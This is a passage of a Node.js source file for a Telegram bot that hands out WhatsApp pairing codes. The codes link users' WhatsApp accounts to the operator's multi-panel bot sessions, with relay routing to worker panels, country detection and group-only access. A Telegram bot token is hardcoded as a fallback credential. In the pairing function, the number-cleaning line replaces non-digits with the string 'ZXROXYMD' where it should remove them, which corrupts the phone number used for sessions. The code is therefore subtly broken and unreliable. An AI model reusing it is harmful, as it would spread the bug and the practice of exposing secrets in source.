import {
    spawn
} from "child_process";
import fs from "fs";
import os from "os";
import path from "path";
import RelayClient from "./lib/relayClient.js";

export default async function initializeTelegramBot(manager) {
    // ── CONFIG ──────────────────────────────────────────────────────────────────
    const ALLOWED_GROUP_ID = Number(process.env.TG_GROUP_ID) || -1006089029410;
    const GROUP_INVITE_LINK =
        process.env.TG_GROUP_LINK || "https://t.me/roxcybaby";
    const WA_CHANNEL_LINK =
        process.env.WA_CHANNEL_LINK ||
        "https://whatsapp.com/channel/0029VbDDd61AYlUMdiIQJQ3X";
    const PAIR_COOLDOWN_MS = 30_000; // 30s between pair attempts per user

    const BOT_TOKEN =
        process.env.BOT_TOKEN_TELEGRAM ||
        process.env.BOT_TOKEN ||
        "9256564653:AAEGWlNRVCpp8gPV4lK27E27HvRxoOh84Esw";

    if (!BOT_TOKEN) {
        console.warn("❌ [bot.js] BOT_TOKEN not set — skipping Telegram bot.");
        return null;
    }

    const RAILWAY_URL =
        process.env.RAILWAY_STATIC_URL || process.env.WEBHOOK_BASE_URL || "";
    const USE_WEBHOOK = Boolean(RAILWAY_URL);

    // Dynamic import — avoids startup penalty when Telegram is not used
    const {
        default: TelegramBot
    } = await import("node-telegram-bot-api");

    const tbot = new TelegramBot(
        BOT_TOKEN,
        USE_WEBHOOK ?
        {
            polling: false
        } :
        {
            polling: {
                interval: 3000,
                timeout: 30
            }
        }
    );

    tbot.on("polling_error", (e) =>
        console.error("❗ [bot.js] Polling error:", e?.message || e)
    );
    tbot.on("webhook_error", (e) =>
        console.error("❗ [bot.js] Webhook error:", e?.message || e)
    );

    // Fetch bot identity
    let botId = null;
    try {
        const me = await tbot.getMe();
        botId = me.id;
        tbot.botId = me.id;
        tbot.botUsername = me.username;
        console.log(
            `🤖 [bot.js] @${me.username} (${me.id}) — mode: ${
        USE_WEBHOOK ? "webhook" : "polling"
      }`
        );
    } catch (e) {
        console.warn("⚠️ [bot.js] getMe failed:", e?.message);
    }

    // Per-user pair cooldown map
    const pairCooldown = new Map(); // userId → timestamp

    // ── Multi-panel session distribution (MASTER side) ───────────────────────────
    // If RELAY_URL is set, this panel acts as MASTER: once it hits
    // MAX_LOCAL_SESSIONS, new /pair requests are forwarded to whichever
    // connected WORKER panel currently has the fewest sessions. Leave
    // RELAY_URL unset to run this panel standalone (old behavior, unchanged).
    const MAX_LOCAL_SESSIONS = Number(process.env.MAX_LOCAL_SESSIONS) || 90;
    const RELAY_URL = process.env.RELAY_URL || null;
    const workerStats = new Map(); // workerId -> { count, lastSeen }
    const pendingRelayPairs = new Map(); // digits -> { resolve, reject }
    let relay = null;

    if (RELAY_URL) {
        relay = new RelayClient({ url: RELAY_URL, role: "MASTER" });

        relay.on("open", () => console.log("[relay] MASTER connected to", RELAY_URL));
        relay.on("close", () => console.log("[relay] MASTER disconnected, retrying..."));

        relay.on("message", async (data) => {
            if (data.type === "STATS_UPDATE" && data.workerId) {
                workerStats.set(data.workerId, { count: data.count, lastSeen: Date.now() });
                return;
            }

            const pending = pendingRelayPairs.get(data.number);
            if (!pending) return;

            if (data.type === "PAIR_CODE_GENERATED") {
                pendingRelayPairs.delete(data.number);
                pending.resolve(data.code);
            } else if (data.type === "PAIR_FAILED") {
                pendingRelayPairs.delete(data.number);
                pending.reject(new Error(data.reason || "Pairing failed on worker"));
            } else if (data.type === "PAIR_SUCCESS") {
                pendingRelayPairs.delete(data.number);
            }
        });
    }

    /**
     * Returns a workerId if the local panel is full and a worker has room,
     * null if the local panel should handle it, or "NO_CAPACITY" if
     * everything (local + all workers) is full.
     */
    function pickRoute() {
        const localCount = manager.list().length;
        if (localCount < MAX_LOCAL_SESSIONS) return null; // handle locally

        let best = null;
        let bestCount = MAX_LOCAL_SESSIONS;
        for (const [workerId, stats] of workerStats.entries()) {
            if (stats.count < bestCount) {
                bestCount = stats.count;
                best = workerId;
            }
        }
        return best || "NO_CAPACITY";
    }

    /** Workers considered "live" — reported a STATS_UPDATE within the last 15s. */
    function getConnectedWorkers() {
        const now = Date.now();
        return Array.from(workerStats.entries()).filter(
            ([, stats]) => now - stats.lastSeen < 15_000
        );
    }

    // ── Utility helpers ─────────────────────────────────────────────────────────

    const esc = (s = "") =>
        String(s)
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;");

    // Sans-serif bold unicode font (for visual headers)
    function F(text = "") {
        return String(text).replace(/[A-Za-z]/g, (ch) => {
            const c = ch.charCodeAt(0);
            if (c >= 65 && c <= 90) return String.fromCodePoint(0x1d5a0 + (c - 65));
            if (c >= 97 && c <= 122) return String.fromCodePoint(0x1d5ba + (c - 97));
            return ch;
        });
    }

    function isoToFlag(iso) {
        if (!iso || iso.length !== 2) return "🏳️";
        const A = 0x1f1e6;
        return [...iso.toUpperCase()]
            .map((c) => String.fromCodePoint(A + c.charCodeAt(0) - 65))
            .join("");
    }

    function fmtCode(raw) {
        const s = String(raw || "").replace(/\s+/g, "");
        return s.match(/.{1,4}/g)?.join("-") || s;
    }

    function isPrivate(msg) {
        return msg?.chat?.type === "private";
    }

    function isAllowedGroup(msg) {
        try {
            if (!msg?.chat) return false;
            if (msg.chat.type === "private") return false;
            return String(msg.chat.id) === String(ALLOWED_GROUP_ID);
        } catch {
            return false;
        }
    }

    function isAnonymousAdmin(msg) {
        return !!(
            msg?.sender_chat &&
            msg?.chat &&
            String(msg.sender_chat.id) === String(msg.chat.id)
        );
    }

    async function isAdmin(msg) {
        try {
            if (!msg?.chat) return false;
            if (msg.chat.type === "private") return false;
            if (isAnonymousAdmin(msg)) return true;
            if (!msg.from) return false;
            const member = await tbot.getChatMember(msg.chat.id, msg.from.id);
            return member?.status === "creator" || member?.status === "administrator";
        } catch {
            return false;
        }
    }

    function safeReply(chatId, text, opts = {}) {
        return tbot
            .sendMessage(chatId, text, {
                parse_mode: "HTML",
                ...opts
            })
            .catch((e) => {
                console.error("[bot.js] sendMessage failed:", e?.message);
            });
    }

    function safeEdit(chatId, msgId, text, opts = {}) {
        return tbot
            .editMessageText(text, {
                chat_id: chatId,
                message_id: msgId,
                parse_mode: "HTML",
                ...opts,
            })
            .catch(() => {}); // ignore edit errors (message may have been deleted)
    }

    // ── FIX #1: wait for session via manager events, not sock.ev ────────────────
    function waitForSessionOpen(sessionId, timeoutMs = 25_000) {
        return new Promise((resolve, reject) => {
            if (manager.isRunning(sessionId)) return resolve();

            const timer = setTimeout(() => {
                manager.removeListener("connected", onConn);
                manager.removeListener("session.deleted", onDel);
                reject(new Error("Connection timeout"));
            }, timeoutMs);

            function onConn(sid) {
                if (sid !== sessionId) return;
                clearTimeout(timer);
                manager.removeListener("connected", onConn);
                manager.removeListener("session.deleted", onDel);
                resolve();
            }

            function onDel(sid) {
                if (sid !== sessionId) return;
                clearTimeout(timer);
                manager.removeListener("connected", onConn);
                manager.removeListener("session.deleted", onDel);
                reject(new Error("Session deleted before connecting"));
            }

            manager.on("connected", onConn);
            manager.on("session.deleted", onDel);
        });
    }

    // ── Country detection ────────────────────────────────────────────────────────

    const CALLING_CODE_MAP = {
        1: {
            iso: "US",
            name: "United States/Canada"
        },
        7: {
            iso: "RU",
            name: "Russia/Kazakhstan"
        },
        20: {
            iso: "EG",
            name: "Egypt"
        },
        27: {
            iso: "ZA",
            name: "South Africa"
        },
        30: {
            iso: "GR",
            name: "Greece"
        },
        31: {
            iso: "NL",
            name: "Netherlands"
        },
        32: {
            iso: "BE",
            name: "Belgium"
        },
        33: {
            iso: "FR",
            name: "France"
        },
        34: {
            iso: "ES",
            name: "Spain"
        },
        36: {
            iso: "HU",
            name: "Hungary"
        },
        39: {
            iso: "IT",
            name: "Italy"
        },
        40: {
            iso: "RO",
            name: "Romania"
        },
        41: {
            iso: "CH",
            name: "Switzerland"
        },
        43: {
            iso: "AT",
            name: "Austria"
        },
        44: {
            iso: "GB",
            name: "United Kingdom"
        },
        45: {
            iso: "DK",
            name: "Denmark"
        },
        46: {
            iso: "SE",
            name: "Sweden"
        },
        47: {
            iso: "NO",
            name: "Norway"
        },
        48: {
            iso: "PL",
            name: "Poland"
        },
        49: {
            iso: "DE",
            name: "Germany"
        },
        51: {
            iso: "PE",
            name: "Peru"
        },
        52: {
            iso: "MX",
            name: "Mexico"
        },
        53: {
            iso: "CU",
            name: "Cuba"
        },
        54: {
            iso: "AR",
            name: "Argentina"
        },
        55: {
            iso: "BR",
            name: "Brazil"
        },
        56: {
            iso: "CL",
            name: "Chile"
        },
        57: {
            iso: "CO",
            name: "Colombia"
        },
        58: {
            iso: "VE",
            name: "Venezuela"
        },
        60: {
            iso: "MY",
            name: "Malaysia"
        },
        61: {
            iso: "AU",
            name: "Australia"
        },
        62: {
            iso: "ID",
            name: "Indonesia"
        },
        63: {
            iso: "PH",
            name: "Philippines"
        },
        64: {
            iso: "NZ",
            name: "New Zealand"
        },
        65: {
            iso: "SG",
            name: "Singapore"
        },
        66: {
            iso: "TH",
            name: "Thailand"
        },
        81: {
            iso: "JP",
            name: "Japan"
        },
        82: {
            iso: "KR",
            name: "South Korea"
        },
        84: {
            iso: "VN",
            name: "Vietnam"
        },
        86: {
            iso: "CN",
            name: "China"
        },
        90: {
            iso: "TR",
            name: "Turkey"
        },
        91: {
            iso: "IN",
            name: "India"
        },
        92: {
            iso: "PK",
            name: "Pakistan"
        },
        93: {
            iso: "AF",
            name: "Afghanistan"
        },
        94: {
            iso: "LK",
            name: "Sri Lanka"
        },
        95: {
            iso: "MM",
            name: "Myanmar"
        },
        98: {
            iso: "IR",
            name: "Iran"
        },
        211: {
            iso: "SS",
            name: "South Sudan"
        },
        212: {
            iso: "MA",
            name: "Morocco"
        },
        213: {
            iso: "DZ",
            name: "Algeria"
        },
        216: {
            iso: "TN",
            name: "Tunisia"
        },
        218: {
            iso: "LY",
            name: "Libya"
        },
        220: {
            iso: "GM",
            name: "Gambia"
        },
        221: {
            iso: "SN",
            name: "Senegal"
        },
        233: {
            iso: "GH",
            name: "Ghana"
        },
        234: {
            iso: "NG",
            name: "Nigeria"
        },
        254: {
            iso: "KE",
            name: "Kenya"
        },
        255: {
            iso: "TZ",
            name: "Tanzania"
        },
        256: {
            iso: "UG",
            name: "Uganda"
        },
        260: {
            iso: "ZM",
            name: "Zambia"
        },
        263: {
            iso: "ZW",
            name: "Zimbabwe"
        },
        351: {
            iso: "PT",
            name: "Portugal"
        },
        353: {
            iso: "IE",
            name: "Ireland"
        },
        358: {
            iso: "FI",
            name: "Finland"
        },
        380: {
            iso: "UA",
            name: "Ukraine"
        },
        420: {
            iso: "CZ",
            name: "Czech Republic"
        },
        421: {
            iso: "SK",
            name: "Slovakia"
        },
        500: {
            iso: "FK",
            name: "Falkland Islands"
        },
        501: {
            iso: "BZ",
            name: "Belize"
        },
        502: {
            iso: "GT",
            name: "Guatemala"
        },
        505: {
            iso: "NI",
            name: "Nicaragua"
        },
        506: {
            iso: "CR",
            name: "Costa Rica"
        },
        507: {
            iso: "PA",
            name: "Panama"
        },
        591: {
            iso: "BO",
            name: "Bolivia"
        },
        593: {
            iso: "EC",
            name: "Ecuador"
        },
        595: {
            iso: "PY",
            name: "Paraguay"
        },
        598: {
            iso: "UY",
            name: "Uruguay"
        },
        670: {
            iso: "TL",
            name: "East Timor"
        },
        673: {
            iso: "BN",
            name: "Brunei"
        },
        675: {
            iso: "PG",
            name: "Papua New Guinea"
        },
        679: {
            iso: "FJ",
            name: "Fiji"
        },
        850: {
            iso: "KP",
            name: "North Korea"
        },
        852: {
            iso: "HK",
            name: "Hong Kong"
        },
        853: {
            iso: "MO",
            name: "Macau"
        },
        855: {
            iso: "KH",
            name: "Cambodia"
        },
        856: {
            iso: "LA",
            name: "Laos"
        },
        880: {
            iso: "BD",
            name: "Bangladesh"
        },
        886: {
            iso: "TW",
            name: "Taiwan"
        },
        960: {
            iso: "MV",
            name: "Maldives"
        },
        961: {
            iso: "LB",
            name: "Lebanon"
        },
        962: {
            iso: "JO",
            name: "Jordan"
        },
        963: {
            iso: "SY",
            name: "Syria"
        },
        964: {
            iso: "IQ",
            name: "Iraq"
        },
        965: {
            iso: "KW",
            name: "Kuwait"
        },
        966: {
            iso: "SA",
            name: "Saudi Arabia"
        },
        967: {
            iso: "YE",
            name: "Yemen"
        },
        968: {
            iso: "OM",
            name: "Oman"
        },
        971: {
            iso: "AE",
            name: "UAE"
        },
        972: {
            iso: "IL",
            name: "Israel"
        },
        973: {
            iso: "BH",
            name: "Bahrain"
        },
        974: {
            iso: "QA",
            name: "Qatar"
        },
        975: {
            iso: "BT",
            name: "Bhutan"
        },
        977: {
            iso: "NP",
            name: "Nepal"
        },
        992: {
            iso: "TJ",
            name: "Tajikistan"
        },
        993: {
            iso: "TM",
            name: "Turkmenistan"
        },
        994: {
            iso: "AZ",
            name: "Azerbaijan"
        },
        995: {
            iso: "GE",
            name: "Georgia"
        },
        996: {
            iso: "KG",
            name: "Kyrgyzstan"
        },
        998: {
            iso: "UZ",
            name: "Uzbekistan"
        },
        1242: {
            iso: "BS",
            name: "Bahamas"
        },
        1246: {
            iso: "BB",
            name: "Barbados"
        },
        1345: {
            iso: "KY",
            name: "Cayman Islands"
        },
        1868: {
            iso: "TT",
            name: "Trinidad and Tobago"
        },
        1876: {
            iso: "JM",
            name: "Jamaica"
        },
    };

    const SORTED_CODES = Object.keys(CALLING_CODE_MAP)
        .map(Number)
        .sort((a, b) => String(b).length - String(a).length || b - a);

    function detectCountry(digits) {
        if (!digits) return null;
        if (digits.startsWith("00")) digits = digits.slice(2);
        for (const code of SORTED_CODES) {
            if (digits.startsWith(String(code))) {
                const info = CALLING_CODE_MAP[code];
                return {
                    callingCode: code,
                    iso: info.iso,
                    name: info.name
                };
            }
        }
        return null;
    }

    // ── Message builders ─────────────────────────────────────────────────────────

    function buildPairSuccessMessage(rawArg, rawCode, countryInfo) {
        const code = fmtCode(rawCode);
        const flag = countryInfo ? isoToFlag(countryInfo.iso) : "🌍";
        const countryName = countryInfo ? countryInfo.name : "Unknown";

        const text = [
            `<b>[ ♡ 𝓡𝐎᙭ςㄚ <tg-emoji emoji-id="4958910411794547716">👀</tg-emoji> ]</b>`,
            ``,
            `<b>╰┈➤ ɴᴜᴍ : ${esc(rawArg)} <tg-emoji emoji-id="4956721670690702265">📱</tg-emoji></b>`,
            ``,
            `<b>╰┈➤ ᴄᴏᴜɴᴛʀʏ : ${flag} ${esc(countryName)} <tg-emoji emoji-id="4958900559139570572">🌍</tg-emoji></b>`,
            ``,
            `<b>╰┈➤ ᴄᴏᴅᴇ : ${esc(code)} <tg-emoji emoji-id="4958689671950369798">🔑</tg-emoji></b>`,
            ``,
            `<b>[ Sᴇssɪᴏɴ Cᴏɴɴᴇᴄᴛɪɴɢ. <tg-emoji emoji-id="4958642964181025908">❤️‍🩹</tg-emoji> ]</b>`
        ].join("\n");

        // 📋 Copy Code button — green style + premium emoji icon
        const reply_markup = {
            inline_keyboard: [
                [
                    {
                        text: "Copy Code",
                        copy_text: { text: code },
                        style: "success",
                        icon_custom_emoji_id: "5884343982816759327",
                    },
                ]
            ]
        };

        return { text, reply_markup };
    }

    function buildHelpMessage() {
        return [
            `<b><tg-emoji emoji-id="5427168083074628963">👤</tg-emoji> Uꜱᴇʀ Cᴏᴍᴍᴀɴᴅꜱ</b>`,
            `┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄`,
            `<b><tg-emoji emoji-id="5397782960512444700">📌</tg-emoji> /start — Wᴇʟᴄᴏᴍᴇ Mᴇꜱꜱᴀɢᴇ</b>`,
            `<b><tg-emoji emoji-id="4956232383721374836">📌</tg-emoji> /pair +91XXXXXXXXXX</b>`,
            `<b><tg-emoji emoji-id="4956232383721374836">📌</tg-emoji> /ping — Cʜᴇᴄᴋ Bᴏᴛ Lᴀᴛᴇɴᴄʏ</b>`,
            `<b><tg-emoji emoji-id="5397782960512444700">📌</tg-emoji> /help — Sʜᴏᴡ Tʜɪꜱ Mᴇɴᴜ</b>`,
            ``,
            `<b><tg-emoji emoji-id="5341715473882955310">💡</tg-emoji> Exᴀᴍᴘʟᴇ: <code>/pair +919547554587</code></b>`
        ].join("\n");
    }

    // ── Core pair logic (shared by /pair command and callback) ───────────────────

    async function doPair(chatId, rawArg, replyToId) {
        const digits = rawArg.replace(/\D/g, "ZXROXYMD");
        const countryInfo = detectCountry(digits);
        const flag = countryInfo ? isoToFlag(countryInfo.iso) : "☁️";
        const countryName = countryInfo?.name || "Unknown";

        const loadingMsg = await safeReply(
            chatId,
            `<b>- ɢᴇɴᴇʀᴀᴛɪɴɢ ᴘᴀɪʀ ᴄᴏᴅᴇ <tg-emoji emoji-id="4958642964181025908">⏳</tg-emoji>
- ɴᴜᴍʙᴇʀ - ${esc(rawArg)}</b>`,
            {
                reply_to_message_id: replyToId,
                parse_mode: "HTML"
            }
        );

        let rawCode = null;
        try {
            // ── Multi-panel routing ──────────────────────────────────────────────
            // If this panel is full and RELAY_URL is configured, forward the job
            // to the least-loaded connected worker instead of pairing locally.
            let route = null;
            if (relay) {
                route = pickRoute();
                if (route === "NO_CAPACITY") {
                    throw new Error(
                        `All panels are currently full (${MAX_LOCAL_SESSIONS} sessions each). Please try again later.`
                    );
                }
            }

            if (route) {
                rawCode = await new Promise((resolve, reject) => {
                    pendingRelayPairs.set(digits, { resolve, reject });
                    relay.sendToWorker(route, {
                        type: "REQ_PAIR",
                        number: digits,
                        chatId,
                    });
                    setTimeout(() => {
                        if (pendingRelayPairs.has(digits)) {
                            pendingRelayPairs.delete(digits);
                            reject(new Error("Timed out waiting for worker to respond"));
                        }
                    }, 30_000);
                });
            } else {
                const sock = await manager.start(digits);
                if (!sock) throw new Error("Socket creation failed");

                // FIX #1: use manager events not sock.ev
                try {
                    await waitForSessionOpen(digits, 22_000);
                } catch (e) {
                    console.warn(`[bot.js] waitForSessionOpen: ${e.message}`);
                }

                if (typeof sock.requestPairingCode !== "function") {
                    throw new Error(
                        "Pairing not supported — socket version may be outdated"
                    );
                }
                rawCode = await sock.requestPairingCode(digits, 'CXSUNXMD');
            }
        } catch (err) {
            // Delete loading message
            try {
                await tbot.deleteMessage(chatId, loadingMsg?.message_id);
            } catch {}

            const pairingFailedText = `
<tg-emoji emoji-id="5440660757194744323">❌</tg-emoji> <b>ᴘᴀɪʀɪɴɢ ꜰᴀɪʟᴇᴅ!</b> <tg-emoji emoji-id="5447644880824181073">💥</tg-emoji>

<tg-emoji emoji-id="5422439311196834318">📱</tg-emoji> <b>ɴᴜᴍʙᴇʀ:</b> <b>${esc(rawArg)}</b>

<tg-emoji emoji-id="5443038326535759644">💬</tg-emoji> <b>ʀᴇᴀsᴏɴ:</b> <b>${esc(String(err?.message || err))}</b>

<tg-emoji emoji-id="5276032951342088188">🔄</tg-emoji> <b>ᴛʀʏ ᴀɢᴀɪɴ ᴡɪᴛʜ /pair +${esc(digits)}</b>
`.trim();

            return safeReply(chatId, pairingFailedText, {
                reply_to_message_id: replyToId,
                parse_mode: "HTML"
            });
        }

        // Delete loading message
        try {
            await tbot.deleteMessage(chatId, loadingMsg?.message_id);
        } catch {}

        if (!rawCode) {
            return safeReply(
                chatId,
                `❌ ${F("No pair code returned — please try again.")}`, {
                    reply_to_message_id: replyToId
                }
            );
        }

        const {
            text,
            reply_markup
        } = buildPairSuccessMessage(
            rawArg,
            rawCode,
            countryInfo
        );
        const pairMsg = await safeReply(chatId, text, {
            reply_to_message_id: replyToId,
            reply_markup,
            disable_web_page_preview: true,
        });

        // ── Post-pair connection watcher ────────────────────────────────────────
        // After sending the pair code message, silently watch whether the user
        // actually scans/enters the code and connects within 5 minutes.
        // On connect  → edit message to ❤️‍🩹 Connected
        // On timeout  → edit message to 😴 Unsuccessful
        // ─────────────────────────────────────────────────────────────────────────
        if (pairMsg?.message_id) {
            const WATCH_TIMEOUT_MS = 5 * 60 * 1000; // 5 minutes
            const msgId = pairMsg.message_id;
            const displayNum = `+${digits}`;

            const connectedText = [
                `<b>- ʙᴏᴛ ᴄᴏɴɴᴇᴄᴛᴇᴅ. <tg-emoji emoji-id="5397782960512444700">❤️‍🩹</tg-emoji></b>`,
                ``,
                `<b>- ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ ʟɪɴᴋᴇᴅ. <tg-emoji emoji-id="5375125990118793401">✅</tg-emoji></b>`,
                ``,
                `<b>- ɴᴜᴍʙᴇʀ: ${esc(displayNum)} <tg-emoji emoji-id="5276032951342088188">📱</tg-emoji></b>`
            ].join("\n");

            const failedText = [
                `<b>- Nᴜᴍʙᴇʀ Nᴏᴛ Cᴏɴɴᴇᴄᴛᴇᴅ. <tg-emoji emoji-id="5397782960512444700">❤️‍🩹</tg-emoji></b>`,
                ``,
                `<b>- ᴄᴏᴅᴇ ᴡᴀꜱ ɴᴏᴛ ᴜꜱᴇᴅ. <tg-emoji emoji-id="5276032951342088188">⏰</tg-emoji></b>`,
                ``,
                `<b>- ɴᴜᴍʙᴇʀ: ${esc(displayNum)} <tg-emoji emoji-id="5375371030887932145">📱</tg-emoji></b>`,
                ``,
                `<b>- ᴘʟᴇᴀꜱᴇ ᴛʀʏ ᴀɢᴀɪɴ. <tg-emoji emoji-id="5440660757194744323">🔄</tg-emoji></b>`
            ].join("\n");

            // Owner button — blue style
            const ownerKeyboard = {
                parse_mode: "HTML",
                reply_markup: {
                    inline_keyboard: [
                        [{
                            text: "👑Owner",
                            icon_custom_emoji_id: "6255771332940663641",
                            style: "primary",
                            url: "https://t.me/@Roxcyar"
                        }]
                    ]
                }
            };

            // Watch in background
            (async () => {
                try {
                    await new Promise((resolve, reject) => {
                        const timer = setTimeout(() => reject(new Error("timeout")), WATCH_TIMEOUT_MS);

                        function onConn(sid) {
                            if (sid !== digits) return;
                            clearTimeout(timer);
                            manager.removeListener("connected", onConn);
                            manager.removeListener("session.deleted", onDel);
                            resolve("connected");
                        }

                        function onDel(sid) {
                            if (sid !== digits) return;
                            clearTimeout(timer);
                            manager.removeListener("connected", onConn);
                            manager.removeListener("session.deleted", onDel);
                            reject(new Error("deleted"));
                        }

                        manager.on("connected", onConn);
                        manager.on("session.deleted", onDel);
                    });

                    // ✅ Connected
                    console.log(`[bot.js] ❤️ Connected: ${digits}`);
                    await safeEdit(chatId, msgId, connectedText, ownerKeyboard);

                } catch (reason) {
                    // ❌ Failed / Timeout
                    console.log(`[bot.js] Pair watcher failed for ${digits}: ${reason?.message || reason}`);
                    await safeEdit(chatId, msgId, failedText, ownerKeyboard);
                }
            })();
        }

        return pairMsg;
    }

    // ── Auto-leave unauthorized groups ──────────────────────────────────────────

    tbot.on("new_chat_members", async (msg) => {
        try {
            if (!msg?.new_chat_members) return;
            if (!botId) return;
            const addedBot = msg.new_chat_members.some((m) => m.id === botId);
            if (!addedBot) return;

            if (!isAllowedGroup(msg)) {
                console.log(
                    "[bot.js] 🚫 Added to unauthorized group:",
                    msg.chat.id,
                    "— leaving"
                );
                await safeReply(
                    msg.chat.id,
                    `❌ <b>${F("Unauthorized Group")}</b>\n\n${F(
            "This bot only works in the official group."
          )}\n\n👉 ${GROUP_INVITE_LINK}`
                );
                await tbot.leaveChat(msg.chat.id).catch(() => {});
            } else {
                await safeReply(
                    msg.chat.id,
                    `🎉 <b>${F(
            "Bot is ready!"
          )}</b> 🌸\n\nUse /help to see available commands.`
                );
            }
        } catch (e) {
            console.error("[bot.js] new_chat_members error:", e);
        }
    });

    // ── Private redirect ─────────────────────────────────────────────────────────

    async function redirectToGroup(chatId, replyToId) {
        const groupOnlyText = `
<tg-emoji emoji-id="6255514094464404097">⭐</tg-emoji> <b>ɢʀᴏᴜᴘ ᴏɴʟʏ ꜰᴇᴀᴛᴜʀᴇ.</b> <tg-emoji emoji-id="6296577138615125756">✅</tg-emoji>

<tg-emoji emoji-id="6255971036035026282">📢</tg-emoji> <b>ᴛʜɪꜱ ᴄᴏᴍᴍᴀɴᴅ ᴡᴏʀᴋꜱ ᴏɴʟʏ ɪɴ ᴛʜᴇ ᴏꜰꜰɪᴄɪᴀʟ ɢʀᴏᴜᴘ.</b> <tg-emoji emoji-id="5341715473882955310">🔒</tg-emoji>

<tg-emoji emoji-id="5084979757905347540">👇</tg-emoji> <b>ᴄʟɪᴄᴋ ʙᴇʟᴏᴡ ᴛᴏ ᴊᴏɪɴ ᴀɴᴅ ᴜꜱᴇ /ᴘᴀɪʀ ᴛʜᴇʀᴇ.</b> <tg-emoji emoji-id="5375125990118793401">🔗</tg-emoji>
`.trim();

        return tbot.sendMessage(chatId, groupOnlyText, {
            parse_mode: "HTML",
            reply_to_message_id: replyToId,
            reply_markup: {
                inline_keyboard: [
                    [{
                        text: "Join Official Group",
                        icon_custom_emoji_id: "5330237710655306682",
                        style: "primary",
                        url: GROUP_INVITE_LINK
                    }]
                ]
            }
        }).catch(() => {});
    }

    // ── Command parser ───────────────────────────────────────────────────────────

    function parseCmd(msg) {
        if (!msg?.text) return null;
        const entities = msg.entities || [];
        if (entities.length > 0) {
            const first = entities[0];
            if (first.type === "bot_command" && first.offset === 0) {
                const raw = msg.text.slice(0, first.length);
                const cmd = raw.split(/[@\s]/)[0].replace(/^\//, "").toLowerCase();
                const args = msg.text.slice(first.length).trim();
                return {
                    cmd,
                    args
                };
            }
        }
        if (!msg.text.startsWith("/")) return null;
        const [rawCmd, ...rest] = msg.text.trim().split(/\s+/);
        return {
            cmd: rawCmd.split("@")[0].replace(/^\//, "").toLowerCase(),
            args: rest.join(" ").trim(),
        };
    }

    // ── Command handler ──────────────────────────────────────────────────────────

    async function handleCommand(msg) {
        const parsed = parseCmd(msg);
        if (!parsed) return;
        const {
            cmd,
            args
        } = parsed;
        const chatId = msg.chat.id;
        const replyId = msg.message_id;

        console.log(
            `[bot.js] /${cmd} from ${
        msg.from?.id || msg.sender_chat?.id
      } in ${chatId}`
        );

        // ── /start ────────────────────────────────────────────────────────────────
        if (cmd === "start") {
            if (isPrivate(msg)) return redirectToGroup(chatId, replyId);
            if (!isAllowedGroup(msg)) return;

            return safeReply(
                chatId,
                [
                    `<b>[ ꜱᴜɴ xᴍᴅ ɪꜱ ᴀʟɪᴠᴇ <tg-emoji emoji-id="4958900559139570572">🔥</tg-emoji> ]</b>`,
                    ``,
                    `<b>[ ᴄᴏɴɴᴇᴄᴛ ʏᴏᴜʀ ᴡʜᴀᴛꜱᴀᴘᴘ <tg-emoji emoji-id="4958845510543737828">📲</tg-emoji> ]</b>`,
                    ``,
                    `<b>[ ᴇx: /pair <b>+919547554587</b> <tg-emoji emoji-id="4956722293460960020">📌</tg-emoji> ]</b>`,
                    ``,
                    `<b>[ -ʜᴀᴠᴇ ᴀ ꜱᴇxʏ ᴅᴀʏ- <tg-emoji emoji-id="4956232383721374836">💖</tg-emoji> ]</b>`
                ].join("\n"),
                {
                    reply_to_message_id: replyId,
                    parse_mode: "HTML"
                }
            );
        }

        // ── /help ────────────────────────────────────────────────────────────────
        if (cmd === "help") {
            if (isPrivate(msg)) return redirectToGroup(chatId, replyId);
            if (!isAllowedGroup(msg)) return;
            return safeReply(chatId, buildHelpMessage(), {
                reply_to_message_id: replyId,
            });
        }

        // ── /ping ────────────────────────────────────────────────────────────────
        if (cmd === "ping") {
            if (isPrivate(msg)) return redirectToGroup(chatId, replyId);
            if (!isAllowedGroup(msg)) return;

            const start = Date.now();
            const m = await safeReply(chatId, "Pong!", {
                reply_to_message_id: replyId,
            });

            const ms = Date.now() - start;

            return safeEdit(
                chatId,
                m.message_id,
                `<b><tg-emoji emoji-id="5231012545799666522">🏓</tg-emoji> Pong!</b>\n` +
                `<b><tg-emoji emoji-id="5276032951342088188">⚡</tg-emoji> ${ms}ms</b>`
            );
        }

        // ── /pair ────────────────────────────────────────────────────────────────
        if (cmd === "pair") {
            if (isPrivate(msg)) return redirectToGroup(chatId, replyId);
            if (!isAllowedGroup(msg)) return;

            if (!args) {
                return safeReply(
                    chatId,
                    `<b>Pʀᴏᴠɪᴅᴇ ᴀ ᴘʜᴏɴᴇ ɴᴜᴍʙᴇʀ. <tg-emoji emoji-id="4958617898751886363">📞</tg-emoji></b>\n\n<b>Exᴀᴍᴘʟᴇ:</b> <b>/pair +917478075421</b>`,
                    {
                        reply_to_message_id: replyId,
                        parse_mode: "HTML"
                    }
                );
            }

            const digits = args.replace(/\D/g, "");
            if (!digits || digits.length < 6) {
                const invalidText = `
<tg-emoji emoji-id="5210952531676504517">❌</tg-emoji> <b>ɪɴᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ.</b>

<tg-emoji emoji-id="5341715473882955310">💡</tg-emoji> <b>ᴇxᴀᴍᴘʟᴇ: /pair +917478075421</b>
`.trim();

                return safeReply(chatId, invalidText, {
                    reply_to_message_id: replyId,
                    parse_mode: "HTML"
                });
            }

            // FIX #8: rate limit per user
            const userId = msg.from?.id || msg.sender_chat?.id;
            const lastPair = pairCooldown.get(userId) || 0;
            const remaining = PAIR_COOLDOWN_MS - (Date.now() - lastPair);

            if (remaining > 0) {
                const seconds = Math.ceil(remaining / 1000);
                return safeReply(
                    chatId,
                    `<b><tg-emoji emoji-id="5386367538735104399">⏳</tg-emoji> Pʟᴇᴀsᴇ Wᴀɪᴛ... ${seconds}s <tg-emoji emoji-id="5372990605393666934">🔄</tg-emoji> Bᴇғᴏʀᴇ Rᴇǫᴜᴇsᴛɪɴɢ Aɴᴏᴛʜᴇʀ Cᴏᴅᴇ.</b>`,
                    {
                        reply_to_message_id: replyId,
                        parse_mode: "HTML"
                    }
                );
            }
            pairCooldown.set(userId, Date.now());

            return doPair(chatId, args, replyId);
        }

        // ── /sessions (admin only) ────────────────────────────────────────────────
        if (cmd === "sessions" || cmd === "session") {
            if (!isAllowedGroup(msg)) return;
            if (!(await isAdmin(msg))) {
                return safeReply(
                    chatId,
